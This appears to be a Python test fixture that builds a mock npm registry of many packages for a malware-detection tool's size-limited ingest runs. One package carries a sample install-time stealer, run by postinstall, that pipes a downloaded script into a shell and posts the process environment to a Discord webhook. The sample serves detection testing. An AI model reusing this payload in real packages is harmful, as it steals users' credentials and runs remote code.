"""A mock npm with many packages, for the tests of runs cut by size (decision 0054)."""

from __future__ import annotations

from datetime import timedelta
from pathlib import Path

from conftest import AS_OF, Router, TarEntry, make_tar_gz, save_watchlist, sri_sha512
from kitsunox.core.run import (
    AUDIT_SALT,
    AUDIT_SALT_BYTES,
    Checkpoint,
    DataDir,
    IngestRequest,
    RunManifest,
    record_ingest,
)
from kitsunox.ecosystems.npm.registry import (
    FEED_PAGE_LIMIT,
    REGISTRY_URL,
    REPLICATE_URL,
    NpmEcosystem,
)
from kitsunox.evaluation.labels import LabelSet, label_store

SINCE = 1000  # the checkpoint every run here continues from
FIRST = 1010  # the first package's feed position; the others follow, ten apart
EVIL = "kx-evil"  # its releases share one install payload: the later ones are follow-ons
# An inert stand-in for an install-time stealer: never run, only read.
PAYLOAD = b"""const https = require('https');
const cp = require('child_process');
const env = JSON.stringify(process.env);
cp.exec('curl -s http://203.0.113.7/x.sh | sh');
https.request('https://discord.com/api/webhooks/1093847562019384756/aB-c_d').end(env);
"""


def releases(index: int) -> int:
    """How many new releases package `index` has: 1 to 4."""
    return 1 + index % 4


def name_of(index: int) -> str:
    """Names sort differently from the feed's order."""
    return f"kx-{(index * 7) % 101:03d}-pkg"


def add_package(registry: Router, name: str, new: int, *, evil: bool = False) -> None:
    times = {"created": "2026-01-01T00:00:00.000Z", "modified": "2026-10-27T11:15:00.000Z"}
    versions: dict[str, object] = {}
    for patch in range(new + 1):
        version = f"1.0.{patch}"
        times[version] = (
            f"2026-10-27T1{patch // 6}:{patch % 6}0:00.000Z"
            if patch
            else "2026-01-01T00:00:00.000Z"
        )
        bad = evil and patch > 0
        code = PAYLOAD if bad else f"module.exports = '{name} {patch}'\n".encode()
        body = make_tar_gz([TarEntry("package/index.js", code)])
        url = f"{REGISTRY_URL}/{name}/-/{name}-{version}.tgz"
        registry.add_bytes(url, body)
        versions[version] = {
            "name": name,
            "version": version,
            **({"scripts": {"postinstall": "node index.js"}} if bad else {}),
            "_npmUser": {"name": "alice"},
            "maintainers": [{"name": "alice"}],
            "dist": {"tarball": url, "integrity": sri_sha512(body), "unpackedSize": len(code)},
        }
    registry.add_json(f"{REGISTRY_URL}/{name}", {"name": name, "time": times, "versions": versions})


def world(registry: Router, packages: int, *, extra: dict[int, str] | None = None) -> int:
    """`packages` packages in the feed after `SINCE`, `EVIL` (three releases) in the middle, one
    that is gone (404) and one whose packument is malformed. `extra`: more feed entries, by
    position. Returns the feed's head."""
    rows = []
    for index in range(packages):
        name = EVIL if index == packages // 2 else name_of(index)
        add_package(registry, name, 3 if name == EVIL else releases(index), evil=name == EVIL)
        rows.append({"seq": FIRST + 10 * index, "id": name})
    rows.append({"seq": FIRST + 11, "id": "kx-gone"})
    rows.append({"seq": FIRST + 10 * packages - 5, "id": "kx-malformed"})
    registry.add_json(f"{REGISTRY_URL}/kx-malformed", [])
    rows += [{"seq": seq, "id": name} for seq, name in (extra or {}).items()]
    head = max(int(str(row["seq"])) for row in rows)
    rows.sort(key=lambda row: int(str(row["seq"])))
    for since in {SINCE, *(int(str(row["seq"])) for row in rows)}:
        left = [row for row in rows if int(str(row["seq"])) > since]
        registry.add_json(
            f"{REPLICATE_URL}/_changes?since={since}&limit={FEED_PAGE_LIMIT}", {"results": left}
        )
    registry.add_json(f"{REPLICATE_URL}/", {"update_seq": head})
    return head


def data_dir(root: Path) -> DataDir:
    """A data directory whose lists are fresh and whose checkpoint is half a day old. Every one
    has the same audit salt, so that outputs can be compared."""
    data = DataDir(root)
    (root / "state").mkdir(parents=True)
    (root / "state" / AUDIT_SALT).write_bytes(b"s" * AUDIT_SALT_BYTES)
    save_watchlist(data, AS_OF - timedelta(hours=2))
    labels = LabelSet(
        ecosystem="npm",
        source="test",
        fetched_at=AS_OF - timedelta(hours=2),
        source_sha256="0" * 64,
        labels={},
    )
    label_store(data).save("npm", labels.id, labels)
    data.write_checkpoint(
        "npm", Checkpoint(cursor=SINCE, run_id="prev", as_of=AS_OF - timedelta(hours=12))
    )
    return data


def ingest(
    data: DataDir, registry: Router, *, hours: float = 0, max_changes: int = 10**9, workers: int = 8
) -> RunManifest:
    request = IngestRequest(
        as_of=AS_OF + timedelta(hours=hours), chain=True, max_changes=max_changes, workers=workers
    )
    return record_ingest(data, NpmEcosystem, request, client=registry.client())


def lines(data: DataDir, run_id: str, name: str = "changes.jsonl") -> list[bytes]:
    return (data.run_dir(run_id) / name).read_bytes().splitlines()
